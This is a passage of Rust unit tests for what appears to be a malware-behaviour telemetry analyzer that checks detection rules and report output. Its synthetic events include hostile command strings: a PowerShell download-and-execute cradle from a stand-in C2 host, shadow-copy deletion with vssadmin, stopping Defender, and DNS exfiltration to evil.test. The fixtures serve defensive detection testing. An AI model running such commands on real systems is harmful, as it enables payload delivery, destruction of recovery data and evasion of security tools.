            EventKind::ProcessStart,
            r"image-load: C:\Users\Public\Temp\stage_loader.dll",
            TelemetrySource::GuestEtw,
        );
        img_load.timestamp = "2026-11-29T10:00:23Z".to_string();
        img_load.pid = Some(1200);

        let mut wmi_probe = TelemetryEvent::new_now(
            EventKind::ProcessStart,
            "wmic path Win32_BIOS get SerialNumber",
            TelemetrySource::GuestAgent,
        );
        wmi_probe.timestamp = "2026-11-29T10:00:24Z".to_string();
        wmi_probe.process_guid = Some("guid-wmic".to_string());
        wmi_probe.parent_process_guid = Some("guid-ps".to_string());

        let events = vec![parent, drop, child, img_load, wmi_probe];
        let rep = analyze_telemetry("dyn-chain", &"a".repeat(64), b"MZ-clean-bytes", &events);
        let prof = rep.dynamic_profile.expect("dynamic_profile populated");
        assert_eq!(prof.observed_span_secs, 24);
        assert_eq!(prof.max_idle_gap_secs, 20);
        assert_eq!(prof.child_process_count, 2);
        assert_eq!(prof.max_process_tree_depth, 3);
        assert_eq!(prof.etw_events, 2);
        assert_eq!(prof.agent_events, 3);

        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-061"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-062"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-063"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-064"));
        assert!(rep.tags.contains(&"drop-and-execute".to_string()));
        assert!(rep.tags.contains(&"spawn-chain".to_string()));
        assert!(rep.tags.contains(&"dll-sideloading".to_string()));
    }

    #[test]
    fn correlates_ransomware_burst_and_detects_v190_rules_and_suite_telemetry() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "sample.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "ps-scriptblock: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://c2.local/p')",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"named-pipe: \\.\pipe\kinedex_c2_pipe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"process-stop: pid=777 C:\Windows\Defender\MsMpEng.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                "ransomware-burst: 30 rapid file writes (ransom_indicators=6; samples=doc.locked)",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "vssadmin.exe delete shadows /all /quiet",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "port-sweep: 6 distinct network targets/channels probed (a, b, c, d, e, f)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "dns-exfil: 616263.evil.test -> decoded='abc'",
                TelemetrySource::HostNetworkSink,
            ),
        ];

        let sha = "b".repeat(64);
        let mut rep = analyze_telemetry("v190-corr", &sha, b"MZ-clean-bytes", &events);
        let prof = rep.dynamic_profile.as_ref().expect("dynamic_profile");
        // ps-scriptblock and process-stop must not inflate plain child process count
        assert_eq!(prof.child_process_count, 1);

        for expected_rule in [
            "KDX-DYN-065",
            "KDX-DYN-066",
            "KDX-DYN-067",
            "KDX-DYN-068",
            "KDX-DYN-069",
            "KDX-NET-009",
            "KDX-NET-010",
        ] {
            assert!(
                rep.findings.iter().any(|f| f.rule_id == expected_rule),
                "missing expected rule {expected_rule}"
            );
        }
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|p| p.contains(r"\\.\pipe\kinedex_c2_pipe"))
        );

        let corr = compute_suite_correlation(
            rep.risk_score,
            Some(55),
            Some("suspicious".to_string()),
            vec!["Test_Yara".to_string()],
            2,
            true,
        )
        .with_asphdex_context(
            Some("native-complete".to_string()),
            vec!["T1059.001".to_string()],
        )
        .with_ecosystem_telemetry(true, true, Some(12), Some(3));
        rep.suite_correlation = Some(corr);

        let html = crate::render_html_report(&rep, &events);
        assert!(html.contains("AsphDex --behavior: Bağlı"));
        assert!(html.contains("behavior v1"));
        assert!(html.contains("12 olay"));

        let md = crate::render_markdown_summary(&rep);
        assert!(md.contains("behavior=`true`"));
        assert!(md.contains("VespDex=`12 olay`"));
    }
}
